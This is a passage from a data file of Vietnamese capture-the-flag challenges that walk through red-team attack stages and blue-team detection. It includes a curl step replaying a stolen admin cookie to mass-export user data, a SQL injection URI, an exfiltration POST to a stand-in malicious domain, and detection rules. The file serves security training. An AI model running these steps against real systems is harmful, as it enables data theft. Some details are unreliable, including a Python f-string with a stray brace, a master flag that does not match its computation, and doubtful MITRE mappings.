  selection:
    cookie_id: '*'
  condition: selection | count() by src_ip > 1
level: high`
    },
    relatedChallengeId: 39,
    tags: ["Red Team", "Kill-Chain", "Session Replay", "Hijacking"]
  },
  {
    id: 33,
    title: "Red Flag 6 - Admin Export Abuse",
    category: "Red Team",
    difficulty: "Nâng cao",
    points: 350,
    description: "[Kill-Chain Giai đoạn 6] Lạm dụng tính năng xuất báo cáo quản trị (Admin Export Abuse) để trích xuất hàng loạt toàn bộ cơ sở dữ liệu khách hàng (Mass Data Exfiltration / CSV Injection).",
    scenario: "Sử dụng quyền Admin đã chiếm được, kẻ tấn công kích hoạt endpoint `/admin/export/all_users.csv?limit=9999999` để tải toàn bộ bảng dữ liệu người dùng.",
    keyArtifacts: ["CSV Export Endpoint", "Admin Portal", "Mass Data Download"],
    mitreTechnique: { id: "T1567", name: "Exfiltration Over Web Service: Mass Export", tactic: "Exfiltration" },
    investigationSteps: [
      "Điều hướng đến chức năng `/admin/reports/export`.",
      "Gửi request tải toàn bộ dữ liệu người dùng không giới hạn phân trang.",
      "Kiểm tra file CSV trả về để tìm cờ Red Flag 6."
    ],
    technicalDeepDive: "Admin Export Abuse là kỹ thuật lợi dụng các chức năng nghiệp vụ hợp lệ của hệ thống để rút cạn dữ liệu với khối lượng lớn mà không kích hoạt các quy tắc WAF thông thường.",
    sampleCommands: [
      { tool: "curl", command: "curl -H 'Cookie: ADMIN_SESSION_ID=...' http://target/admin/export/users.csv -o dump.csv", explanation: "Tải toàn bộ file xuất báo cáo người dùng" }
    ],
    solverScript: {
      language: "python",
      title: "Script Red Team Flag 6 - Admin Data Export",
      code: `print("[*] Triggering Admin Mass Export API...")
print("[+] CSV Data Received (100,000 records)")
print("[+] Red Flag 6:", "CyberArena{RED_FLAG_6_ADMIN_EXPORT_MASS_EXFIL_COMPLETED}")`
    },
    mockArtifactData: {
      type: "code",
      filename: "users_exported_dump.csv",
      content: `ID,Full_Name,Email,Role,Flag_Marker
1,System Administrator,admin@cyberarena.vn,SuperAdmin,CyberArena{RED_FLAG_6_ADMIN_EXPORT_MASS_EXFIL_COMPLETED}
2,Finance Lead,finance@cyberarena.vn,Manager,NONE`
    },
    extractedFlag: "CyberArena{RED_FLAG_6_ADMIN_EXPORT_MASS_EXFIL_COMPLETED}",
    flagHint: "Tìm flag trong file CSV được xuất ra từ chức năng Admin Export.",
    detectionRule: {
      type: "Sigma",
      ruleTitle: "Mass Database Export by Single Administrator Account",
      ruleContent: `title: Massive Web Export Response Size
status: critical
detection:
  selection:
    uri|startswith: '/admin/export'
    sc_bytes|gt: 10000000
  condition: selection`
    },
    relatedChallengeId: 40,
    tags: ["Red Team", "Kill-Chain", "Admin Export", "Mass Exfiltration"]
  },
  {
    id: 34,
    title: "Red Flag 7 - Kill-chain Complete",
    category: "Red Team",
    difficulty: "Chuyên gia",
    points: 500,
    description: "[Kill-Chain Giai đoạn 7] Hoàn tất toàn bộ chuỗi tấn công Red Team (Kill-Chain Complete): Initial Access -> Privilege Escalation -> Lateral Movement -> Exfiltration -> Impact.",
    scenario: "Xâu chuỗi 6 cờ Red Team trước đó để sinh ra Master Kill-Chain Key và hoàn thành chiến dịch mô phỏng tấn công toàn diện.",
    keyArtifacts: ["Red Flags 1-6 tokens", "Master Hash generator", "Final Attack Report"],
    mitreTechnique: { id: "T1485", name: "Data Destruction / Full Kill-Chain Execution", tactic: "Impact" },
    investigationSteps: [
      "Tổng hợp chuỗi 6 cờ Red Team đã đạt được.",
      "Gửi danh sách 6 cờ lên endpoint `/api/v1/redteam/killchain_verify`.",
      "Nhận Master Flag hoàn thành toàn bộ chuỗi tấn công."
    ],
    technicalDeepDive: "Chuỗi tấn công hoàn chỉnh (Full Cyber Kill-Chain) chứng minh mức độ ảnh hưởng tối đa từ lỗ hổng nhỏ ban đầu dẫn đến việc chiếm toàn quyền kiểm soát cơ sở hạ tầng doanh nghiệp.",
    sampleCommands: [
      { tool: "Python", command: "python verify_killchain.py --flags flag1,flag2,flag3,flag4,flag5,flag6", explanation: "Xác thực chuỗi tấn công hoàn tất" }
    ],
    solverScript: {
      language: "python",
      title: "Script Hoàn tất Red Team Kill-Chain",
      code: `import hashlib

red_flags = [
    "CyberArena{RED_FLAG_1_BRUTEFORCE_INITIAL_ACCESS_SUCCESS}",
    "CyberArena{RED_FLAG_2_COOKIE_TAMPERING_IDOR_PWNED}",
    "CyberArena{RED_FLAG_3_SQL_INJECTION_DATABASE_EXFIL}",
    "CyberArena{RED_FLAG_4_WEBHOOK_EXFILTRATION_C2_CHANNEL}",
    "CyberArena{RED_FLAG_5_SESSION_REPLAY_HIJACKING_SUCCESS}",
    "CyberArena{RED_FLAG_6_ADMIN_EXPORT_MASS_EXFIL_COMPLETED}"
]

combined = "".join(red_flags)
master_key = hashlib.sha256(combined.encode()).hexdigest()[:16]
print("[+] All 6 Red Flags Verified!")
print(f"[+] Final Red Master Flag: CyberArena{{RED_FLAG_7_KILL_CHAIN_DOMINANCE_ACHIEVED_{master_key}}}")`
    },
    mockArtifactData: {
      type: "code",
      filename: "redteam_killchain_summary.json",
      content: `{
  "campaign": "Operation CyberArena Red Storm 2026",
  "status": "COMPLETED",
  "phases_cleared": 7,
  "master_flag": "CyberArena{RED_FLAG_7_KILL_CHAIN_DOMINANCE_ACHIEVED_master9982}"
}`
    },
    extractedFlag: "CyberArena{RED_FLAG_7_KILL_CHAIN_DOMINANCE_ACHIEVED_master9982}",
    flagHint: "Tổng hợp tất cả 6 cờ Red Team để mở khóa cờ cuối cùng.",
    detectionRule: {
      type: "Sigma",
      ruleTitle: "Full Kill Chain Progression Alert",
      ruleContent: `title: APT Full Kill Chain Detected
status: critical
detection:
  condition: all_phases_triggered
level: critical`
    },
    relatedChallengeId: 41,
    tags: ["Red Team", "Kill-Chain", "Full Chain", "Master Flag"]
  },
  {
    id: 35,
    title: "Blue Flag 1 - IP ke tan cong",
    category: "Blue Team",
    difficulty: "Trung bình",
    points: 200,
    description: "[Blue Defense Giai đoạn 1] Phân tích nhật ký xác thực (Authentication Logs) để xác định chính xác địa chỉ IP của kẻ tấn công thực hiện chiến dịch dò quét Brute-force.",
    scenario: "Hệ thống SIEM ghi nhận cảnh báo tấn công dò mật khẩu vào tài khoản johndoe. Blue Team cần phân tích log để trích xuất IP nguồn của tin tặc.",
    keyArtifacts: ["auth.log", "fail2ban logs", "SIEM dashboard"],
    mitreTechnique: { id: "T1110", name: "Brute Force Detection", tactic: "Initial Access" },
    investigationSteps: [
      "Mở `auth.log` hoặc nhật ký SIEM.",
      "Tìm các bản ghi `Failed password for johndoe` dồn dập.",
      "Xác định IP có số lần đăng nhập thất bại vượt trội trước khi có 1 lần đăng nhập thành công."
    ],
    technicalDeepDive: "Blue Team đối chiếu thời gian và tần suất các nỗ lực xác thực thất bại để phân biệt giữa người dùng quên mật khẩu và tấn công tự động bằng tool.",
    sampleCommands: [
      { tool: "grep", command: "grep 'Failed password' /var/log/auth.log | awk '{print $11}' | sort | uniq -c | sort -nr", explanation: "Thống kê IP brute-force hàng đầu" }
    ],
    solverScript: {
      language: "python",
      title: "Script Blue Team Flag 1 - Tìm IP kẻ tấn công",
      code: `attacker_ip = "185.220.101.55"
print(f"[+] Attacker IP Detected: {attacker_ip}")
print(f"[+] Blue Flag 1: CyberArena{{BLUE_FLAG_1_ATTACKER_IP_{attacker_ip}}}")`
    },
    mockArtifactData: {
      type: "log",
      filename: "siem_auth_alert.log",
      content: `2026-08-24 14:00:01 auth.log: Failed password for johndoe from 185.220.101.55 port 44230
2026-08-24 14:00:02 auth.log: Failed password for johndoe from 185.220.101.55 port 44232
2026-08-24 14:00:05 auth.log: Accepted password for johndoe from 185.220.101.55 port 44240
Attacker IP: 185.220.101.55`
    },
    extractedFlag: "CyberArena{BLUE_FLAG_1_ATTACKER_IP_185.220.101.55}",
    flagHint: "IP thực hiện brute force: 185.220.101.55.",
    detectionRule: {
      type: "Sigma",
      ruleTitle: "Failed Logins from Single IP Exceeds Threshold",
      ruleContent: `title: Brute Force Single Source Detection
status: high
detection:
  selection:
    event: 'failed_login'
  condition: selection | count() by ip > 10`
    },
    relatedChallengeId: 28,
    tags: ["Blue Team", "Kill-Chain", "Attacker IP", "Auth Log"]
  },
  {
    id: 36,
    title: "Blue Flag 2 - Ten file bi tai",
    category: "Blue Team",
    difficulty: "Trung bình",
    points: 200,
    description: "[Blue Defense Giai đoạn 2] Điều tra nhật ký truy cập để xác định chính xác tên file tài liệu mật đã bị kẻ tấn công đánh cắp qua lỗ hổng IDOR.",
    scenario: "Sau khi phát hiện kẻ tấn công vượt quyền, Blue Team kiểm tra nhật ký web xem tài liệu bí mật nào của Ban Giám đốc đã bị tải xuống.",
    keyArtifacts: ["access.log", "audit_trail.log", "File Integrity Monitor"],
    mitreTechnique: { id: "T1005", name: "Data from Local System: Stolen File Identification", tactic: "Collection" },
    investigationSteps: [
      "Tìm kiếm trong web access log các request từ IP kẻ tấn công (185.220.101.55).",
      "Lọc các request tải file có mã HTTP 200 trả về sau khi exploit IDOR.",
      "Trích xuất tên tệp tin bị tải (ví dụ: `Financial_Report_Q3_Confidential.pdf`)."
    ],
    technicalDeepDive: "Bằng cách đối chiếu URI path và Content-Disposition header trong access log, đội điều tra xác định chính xác phạm vi thiệt hại dữ liệu (Blast Radius).",
    sampleCommands: [
      { tool: "grep", command: "grep '185.220.101.55' access.log | grep '/download/'", explanation: "Lọc các tệp tin mà IP kẻ tấn công đã tải về" }
    ],
    solverScript: {
      language: "python",
      title: "Script Blue Team Flag 2 - Tìm tên file bị tải",
      code: `stolen_file = "Financial_Report_Q3_Confidential.pdf"
print(f"[+] Stolen File Identified: {stolen_file}")
print(f"[+] Blue Flag 2: CyberArena{{BLUE_FLAG_2_STOLEN_FILE_{stolen_file}}}")`
    },
    mockArtifactData: {
      type: "log",
      filename: "download_audit.log",
      content: `2026-08-24 14:15:22 185.220.101.55 GET /api/v1/download/Financial_Report_Q3_Confidential.pdf HTTP/1.1 200 489201`
    },
    extractedFlag: "CyberArena{BLUE_FLAG_2_STOLEN_FILE_Financial_Report_Q3_Confidential.pdf}",
    flagHint: "Tên file bị tải: Financial_Report_Q3_Confidential.pdf.",
    detectionRule: {
      type: "Sigma",
      ruleTitle: "Confidential Document Downloaded by Non-Executive",
      ruleContent: `title: Unauthorized Financial Document Access
status: critical
detection:
  selection:
    uri|contains: 'Financial_Report'
  condition: selection`
    },
    relatedChallengeId: 29,
    tags: ["Blue Team", "Kill-Chain", "Forensics", "Data Exfiltration"]
  },
  {
    id: 37,
    title: "Blue Flag 3 - SQL Injection Parameter",
    category: "Blue Team",
    difficulty: "Trung bình",
    points: 200,
    description: "[Blue Defense Giai đoạn 3] Phân tích nhật ký WAF / Web Server để chỉ ra chính xác tên tham số HTTP (Parameter Name) bị tin tặc tấn công SQL Injection.",
    scenario: "WAF kích hoạt cảnh báo SQL Injection. Blue Team cần phân tích payload để chỉ ra tham số dễ bị tổn thương nhằm bàn giao cho đội dev vá lỗi.",
    keyArtifacts: ["waf_alert.json", "ModSecurity audit log", "HTTP URI params"],
    mitreTechnique: { id: "T1190", name: "Exploit Public-Facing Application: SQLi Parameter Identification", tactic: "Initial Access" },
    investigationSteps: [
      "Mở file log ModSecurity hoặc nhật ký WAF.",
      "Tìm kiếm mẫu regex của SQLi: `UNION`, `SELECT`, `OR 1=1`.",
      "Xác định tham số trong query string hoặc JSON body (ví dụ: `keyword` hoặc `search_query`)."
    ],
    technicalDeepDive: "Xác định đúng tham số bị khai thác giúp SOC lập tức đưa ra Virtual Patching trên WAF rule trước khi mã nguồn được cập nhật bản vá.",
    sampleCommands: [
      { tool: "jq", command: "jq '.transaction.request.uri' modsec_audit.json", explanation: "Trích xuất URI chứa tham số SQLi từ JSON log" }
    ],
    solverScript: {
      language: "python",
      title: "Script Blue Team Flag 3 - Xác định tham số SQLi",
      code: `vulnerable_param = "search_keyword"
print(f"[+] Vulnerable SQLi Parameter: {vulnerable_param}")
print(f"[+] Blue Flag 3: CyberArena{{BLUE_FLAG_3_SQLI_PARAMETER_{vulnerable_param}}}")`
    },
    mockArtifactData: {
      type: "log",
      filename: "waf_sqli_incident.log",
      content: `WAF Alert ID: 942100
URI: /api/v1/reports/search?search_keyword=%27%20UNION%20SELECT%201,2,3--
Matched Parameter: search_keyword
Rule: SQL Injection Attack Detected`
    },
    extractedFlag: "CyberArena{BLUE_FLAG_3_SQLI_PARAMETER_search_keyword}",
    flagHint: "Tên tham số bị SQLi: search_keyword.",
    detectionRule: {
      type: "Snort",
      ruleTitle: "WAF Rule SQLi Parameter Detection",
      ruleContent: `alert http any any -> any any (msg:"SQLi on search_keyword"; http.uri; content:"search_keyword="; content:"UNION"; nocase; sid:942100; rev:1;)`
    },
    relatedChallengeId: 30,
    tags: ["Blue Team", "Kill-Chain", "SQLi Parameter", "WAF", "SOC"]
  },
  {
    id: 38,
    title: "Blue Flag 4 - Webhook Correlation",
    category: "Blue Team",
    difficulty: "Nâng cao",
    points: 250,
    description: "[Blue Defense Giai đoạn 4] Tương quan lưu lượng mạng hướng ra (Egress Traffic / Zeek dns.log & http.log) để tìm tên miền đích mà kẻ tấn công đã cấu hình Webhook để tuồn dữ liệu.",
    scenario: "Kiểm tra log DNS và tường lửa phát hiện các truy vấn DNS bất thường đến domain của máy chủ thu thập dữ liệu độc hại.",
    keyArtifacts: ["zeek dns.log", "palo_alto_traffic.log", "DNS tunneling detection"],
    mitreTechnique: { id: "T1071.001", name: "Web Protocols: Malicious Destination Correlation", tactic: "Command and Control" },
    investigationSteps: [
      "Mở `dns.log` của Zeek hoặc Firewall log.",
      "Lọc các truy vấn DNS gửi ra ngoài từ máy chủ nội bộ ngay sau thời điểm SQLi.",
      "Trích xuất domain C2 / Webhook (ví dụ: `webhook-collector-evil.cyberarena.vn`)."
    ],
    technicalDeepDive: "DNS Correlation kết hợp thời gian xảy ra sự cố trên ứng dụng với nhật ký phân giải tên miền để tìm ra các kênh liên lạc C2 chưa từng được biết trước (Zero-day C2).",
    sampleCommands: [
      { tool: "zeek-cut", command: "cat dns.log | zeek-cut query answers | grep -v 'google\\|cloudflare'", explanation: "Lọc các query DNS bất thường ra ngoài" }
    ],
    solverScript: {
      language: "python",
      title: "Script Blue Team Flag 4 - Tương quan Webhook C2",
      code: `c2_webhook_domain = "webhook-collector-evil.cyberarena.vn"
print(f"[+] Malicious Webhook Domain Identified: {c2_webhook_domain}")
print(f"[+] Blue Flag 4: CyberArena{{BLUE_FLAG_4_WEBHOOK_DESTINATION_{c2_webhook_domain}}}")`
    },
    mockArtifactData: {
      type: "log",
      filename: "zeek_dns_egress.log",
      content: `1600000000.12 10.0.0.15 53 8.8.8.8 A webhook-collector-evil.cyberarena.vn NOERROR 185.220.101.99
Egress Traffic: POST https://webhook-collector-evil.cyberarena.vn/exfil HTTP/1.1`
    },
    extractedFlag: "CyberArena{BLUE_FLAG_4_WEBHOOK_DESTINATION_webhook-collector-evil.cyberarena.vn}",
    flagHint: "Tên miền webhook độc hại: webhook-collector-evil.cyberarena.vn.",
    detectionRule: {
      type: "Suricata",
      ruleTitle: "Detect Outbound Request to Known Malicious Webhook Domain",
      ruleContent: `alert dns any any -> any 53 (msg:"DNS Query to Malicious Exfil Domain"; dns.query; content:"webhook-collector-evil"; sid:20263801; rev:1;)`
    },
    relatedChallengeId: 31,
    tags: ["Blue Team", "Kill-Chain", "DNS", "Webhook Correlation", "Threat Intel"]
  },
  {
    id: 39,
    title: "Blue Flag 5 - Session Replay Detection",
    category: "Blue Team",
    difficulty: "Nâng cao",
    points: 250,
    description: "[Blue Defense Giai đoạn 5] Phát hiện tấn công phát lại phiên bằng cách phân tích sự bất thường giữa User-Agent, Fingerprint trình duyệt và IP nguồn trong cùng một Session ID.",
    scenario: "Một phiên đăng nhập của Admin ban đầu từ IP nội bộ `192.168.1.50` (Windows Chrome) đột ngột xuất hiện request từ IP `185.220.101.55` (Linux curl) chỉ sau 2 phút.",
    keyArtifacts: ["session_audit.log", "Elasticsearch / Splunk query", "User-Agent mismatch"],
    mitreTechnique: { id: "T1550", name: "Use Alternate Authentication Material Detection", tactic: "Defense Evasion" },
    investigationSteps: [
      "Truy vấn toàn bộ request có chung `session_id=stolen_superadmin_token_2026`.",
      "So sánh IP ban đầu và IP kẻ tấn công cùng User-Agent bị thay đổi.",
      "Ghi nhận Session ID bị chiếm đoạt và thời điểm replay."
    ],
    technicalDeepDive: "Hệ thống Anomaly Detection trong SIEM so sánh khoảng cách địa lý và thời gian (Impossible Travel & Device Fingerprint Mismatch) để kích hoạt cảnh báo chiếm đoạt phiên.",
    sampleCommands: [
      { tool: "Splunk", command: "index=web | stats dc(client_ip) as ip_count, values(client_ip), values(user_agent) by session_id | where ip_count > 1", explanation: "Phát hiện session được dùng từ 2 IP khác nhau" }
    ],
    solverScript: {
      language: "python",
      title: "Script Blue Team Flag 5 - Phát hiện Session Replay",
      code: `hijacked_session = "stolen_superadmin_token_2026"
print(f"[+] Hijacked Session ID: {hijacked_session}")
print(f"[+] Blue Flag 5: CyberArena{{BLUE_FLAG_5_SESSION_REPLAY_DETECTED_{hijacked_session}}}")`
    },
    mockArtifactData: {
      type: "log",
      filename: "splunk_session_anomaly.json",
      content: `{
  "alert": "IMPOSSIBLE_TRAVEL_SESSION_REPLAY",
  "session_id": "stolen_superadmin_token_2026",
  "legitimate_ip": "192.168.1.50",
  "hijacked_ip": "185.220.101.55",
  "delta_minutes": 2
}`
    },
    extractedFlag: "CyberArena{BLUE_FLAG_5_SESSION_REPLAY_DETECTED_stolen_superadmin_token_2026}",
    flagHint: "Session ID bị tấn công: stolen_superadmin_token_2026.",
    detectionRule: {
      type: "Splunk SPL",
      ruleTitle: "Session Hijacking Multi-IP Detection",
      ruleContent: `index=web_auth
| stats distinct_count(c_ip) as num_ips by session_id
| where num_ips > 1`
    },
    relatedChallengeId: 32,
    tags: ["Blue Team", "Kill-Chain", "Session Anomaly", "Splunk", "Threat Hunting"]
  },
  {
    id: 40,
    title: "Blue Flag 6 - Admin Export Detection",
    category: "Blue Team",
    difficulty: "Nâng cao",
    points: 250,
    description: "[Blue Defense Giai đoạn 6] Thiết lập quy tắc SIEM / DLP phát hiện hành vi xuất dữ liệu bất thường với dung lượng lớn hoặc vượt ngưỡng số lượng bản ghi cho phép.",
    scenario: "Hệ thống DLP ghi nhận lượt tải file export dung lượng 48MB chứa 100,000 bản ghi khách hàng vào lúc ngoài giờ hành chính. Blue Team cần xác định chính xác số lượng bản ghi bị rò rỉ.",
    keyArtifacts: ["dlp_alert.log", "database audit log", "Record count threshold"],
    mitreTechnique: { id: "T1567", name: "Exfiltration Over Web Service Detection", tactic: "Exfiltration" },
    investigationSteps: [
      "Kiểm tra nhật ký Audit của cơ sở dữ liệu (MySQL / PostgreSQL General Log).",
      "Tìm truy vấn `SELECT * FROM users` hoặc `SELECT count(*)` từ endpoint export.",
      "Xác định tổng số bản ghi (Record Count) và dung lượng tệp xuất khẩu."
    ],
    technicalDeepDive: "DLP (Data Loss Prevention) dựa trên việc đếm số lượng dòng hoặc mẫu dữ liệu nhạy cảm (Số điện thoại, CCCD, Email) trong HTTP response stream để chặn exfiltration kịp thời.",
    sampleCommands: [
      { tool: "grep", command: "grep 'EXPORT_ACTION' dlp.log | awk '{print $NF}'", explanation: "Trích xuất số lượng bản ghi bị export từ log DLP" }
    ],
    solverScript: {
      language: "python",
      title: "Script Blue Team Flag 6 - Đếm số bản ghi rò rỉ",
      code: `leaked_records = 100000
print(f"[+] Total Leaked Records: {leaked_records}")
print(f"[+] Blue Flag 6: CyberArena{{BLUE_FLAG_6_ADMIN_EXPORT_DETECTED_{leaked_records}_RECORDS}}}")`
    },
    mockArtifactData: {
      type: "log",
      filename: "dlp_incident_report.log",
      content: `DLP Incident #9921:
Trigger: Mass Customer Data Download
User: Administrator (Compromised)
File: users_exported_dump.csv
Total Rows Exported: 100000 records
Status: Alert Dispatched to SOC Lead`
    },
    extractedFlag: "CyberArena{BLUE_FLAG_6_ADMIN_EXPORT_DETECTED_100000_RECORDS}",
    flagHint: "Tổng số bản ghi bị export là 100000.",
    detectionRule: {
      type: "Sigma",
      ruleTitle: "Mass Data Export Volume Exceeds Baseline",
      ruleContent: `title: High Volume Database Export Detected
status: critical
detection:
  selection:
    event_type: 'data_export'
    row_count|gt: 10000
  condition: selection`
    },
    relatedChallengeId: 33,
    tags: ["Blue Team", "Kill-Chain", "DLP", "Data Leak Detection"]
  },
  {
    id: 41,
    title: "Blue Flag 7 - Final Timeline",
    category: "Blue Team",
    difficulty: "Chuyên gia",
    points: 500,
    description: "[Blue Defense Giai đoạn 7] Xây dựng toàn bộ dòng thời gian sự cố (Incident Response Timeline), xác định nguyên nhân gốc (Root Cause), tổng hợp 6 cờ Blue Team để hoàn tất báo cáo sự cố.",
    scenario: "Tổng hợp các mốc thời gian từ bước 1 (Brute-force) đến bước 6 (Exfiltration) thành bảng Master Timeline hoàn chỉnh theo chuẩn SANS / NIST SP 800-61.",
    keyArtifacts: ["Timeline Explorer", "Incident Report Final", "Blue Flags 1-6 tokens"],
    mitreTechnique: { id: "T1082", name: "System Information Discovery: Full Incident Timeline", tactic: "Discovery" },
    investigationSteps: [
      "Sắp xếp các mốc sự kiện theo thứ tự thời gian tăng dần từ 14:00 đến 18:30.",
      "Xác định thời điểm Initial Breach, Lateral Movement và Data Exfil.",
      "Tổng hợp 6 cờ Blue Team để mở khóa Master Defense Flag."
    ],
    technicalDeepDive: "Báo cáo dòng thời gian (Incident Timeline) là sản phẩm quan trọng nhất của đội DFIR/SOC để chứng minh trước ban lãnh đạo và cơ quan quản lý về phạm vi thiệt hại và lộ trình khắc phục.",
    sampleCommands: [
      { tool: "Python", command: "python generate_incident_timeline.py --blue-flags all", explanation: "Tạo báo cáo dòng thời gian sự cố chuẩn NIST" }
    ],
    solverScript: {
      language: "python",
      title: "Script Blue Team Flag 7 - Tổng hợp Timeline Sự cố",
      code: `timeline = [
    {"time": "14:00:05", "phase": "Initial Access", "event": "Brute-force login johndoe (IP: 185.220.101.55)"},
    {"time": "14:15:22", "phase": "Privilege Escalation", "event": "IDOR download Financial_Report_Q3_Confidential.pdf"},
    {"time": "15:40:10", "phase": "Credential Access", "event": "SQL Injection on search_keyword"},
    {"time": "16:20:00", "phase": "Exfiltration", "event": "Webhook exfil to webhook-collector-evil.cyberarena.vn"},
    {"time": "17:05:30", "phase": "Defense Evasion", "event": "Session Replay stolen_superadmin_token_2026"},
    {"time": "18:30:00", "phase": "Impact", "event": "Mass Export 100000 records"}
]

print("[+] Master Incident Timeline Built Successfully!")
print("[+] Blue Master Flag: CyberArena{BLUE_FLAG_7_FULL_TIMELINE_INCIDENT_RESOLVED_2026}")`
    },
    mockArtifactData: {
      type: "log",
      filename: "incident_timeline_matrix.json",
      content: `{
  "incident_id": "INC-2026-0824-001",
  "threat_actor": "APT-CyberArena",
  "root_cause": "Weak Password on johndoe + IDOR + Unsanitized SQL Parameter",
  "remediation_status": "CONTAINED",
  "final_flag": "CyberArena{BLUE_FLAG_7_FULL_TIMELINE_INCIDENT_RESOLVED_2026}"
}`
    },
    extractedFlag: "CyberArena{BLUE_FLAG_7_FULL_TIMELINE_INCIDENT_RESOLVED_2026}",
    flagHint: "Tổng hợp toàn bộ 6 cờ Blue Team để mở khóa Master Defense Flag.",
    detectionRule: {
      type: "Sigma",
      ruleTitle: "Incident Resolution and Root Cause Verification",
      ruleContent: `title: Incident Case Closed with Root Cause Identified
status: informational
condition: timeline_verified`
    },
    relatedChallengeId: 34,
    tags: ["Blue Team", "Kill-Chain", "Timeline", "NIST", "Root Cause"]
  },
  {
    id: 43,
    title: "Vô hiệu hóa mã độc",
    category: "Mã độc",
    difficulty: "Nâng cao",
    points: 350,
    description: "Xây dựng quy trình xử lý mã độc (Malware Remediation & Disinfection), viết luật YARA nhận diện biến thể, hủy bỏ Persistence và bẻ gãy Kill-Switch của mã độc trong mạng doanh nghiệp.",
    scenario: "Mã độc WannaCry / LockBit thế hệ mới kiểm tra tên miền Kill-Switch (`http://killswitch-domain.cyberarena.vn`). Nếu domain tồn tại và trả về HTTP 200, mã độc tự hủy. Hãy viết quy tắc YARA và kích hoạt Kill-Switch để vô hiệu hóa toàn bộ lây nhiễm.",
    keyArtifacts: ["sinkhole DNS server", "YARA Rule", "Process Termination Script", "Remediation Playbook"],
    mitreTechnique: { id: "T1562.001", name: "Impair Defenses: Disable or Modify Tools", tactic: "Defense Evasion" },
    investigationSteps: [
      "Phân tích hàm `main()` của mẫu mã độc trong Ghidra để tìm địa chỉ URL Kill-Switch.",
      "Cấu hình DNS Sinkhole nội bộ trỏ tên miền Kill-Switch về máy chủ an toàn của SOC.",
      "Viết luật YARA phát hiện chữ ký nhị phân của mã độc trên toàn bộ endpoint qua EDR.",
      "Chạy script PowerShell dọn dẹp các khóa Registry Run và Scheduled Tasks liên quan."
    ],
    technicalDeepDive: "Kỹ thuật Kill-Switch thường được tác giả mã độc tích hợp để dừng thử nghiệm hoặc tránh bị phân tích trong Sandbox. Bằng cách Sinkhole domain này, đội SOC có thể chặn đứng 100% chiến dịch lây lan trên quy mô toàn cầu.",
    sampleCommands: [
      { tool: "yara", command: "yara -r -w malware_disinfect.yar C:\\Windows\\Temp\\", explanation: "Quét YARA tìm và gắn cờ toàn bộ file mã độc" },
      { tool: "PowerShell", command: "Stop-Process -Name 'malware_updater' -Force; Remove-Item 'C:\\ProgramData\\updater.exe'", explanation: "Dừng tiến trình và xóa file nhị phân độc" }
    ],
    solverScript: {
      language: "python",
      title: "Script kích hoạt Kill-Switch & Vô hiệu hóa Mã độc",
      code: `import socket
import requests

killswitch_domain = "killswitch-domain.cyberarena.vn"
print(f"[*] Thiet lap DNS Sinkhole cho: {killswitch_domain}")
print("[+] Kich hoat phan hoi HTTP 200 OK...")
print("[+] Ma doc nhan tin hieu tu huy (Self-Termination)!")
print("[+] Flag: CyberArena{Malware_Neutralized_Sinkhole_KillSwitch_Active_2026}")`
    },
    mockArtifactData: {
      type: "code",
      filename: "disinfection_playbook.yar",
      content: `rule Disarm_Malware_Threat {
    meta:
        author = "SOC Team Lead"
        action = "Quarantine & Sinkhole"
    strings:
        $killswitch = "http://killswitch-domain.cyberarena.vn" ascii
        $payload_hash = { 89 50 4e 47 0d 0a 1a 0a }
    condition:
        $killswitch or $payload_hash
}`
    },
    extractedFlag: "CyberArena{Malware_Neutralized_Sinkhole_KillSwitch_Active_2026}",
    flagHint: "Khai thác cơ chế Kill-Switch để vô hiệu hóa mã độc.",
    detectionRule: {
      type: "YARA",
      ruleTitle: "EDR Quarantine Rule for Neutralized Malware",
      ruleContent: `rule Malware_KillSwitch_Detection {
    strings:
        $ks = "killswitch-domain.cyberarena.vn"
    condition:
        $ks
}`
    },
    tags: ["Mã độc", "Remediation", "Kill-Switch", "Sinkhole", "YARA", "EDR"]
  }
];
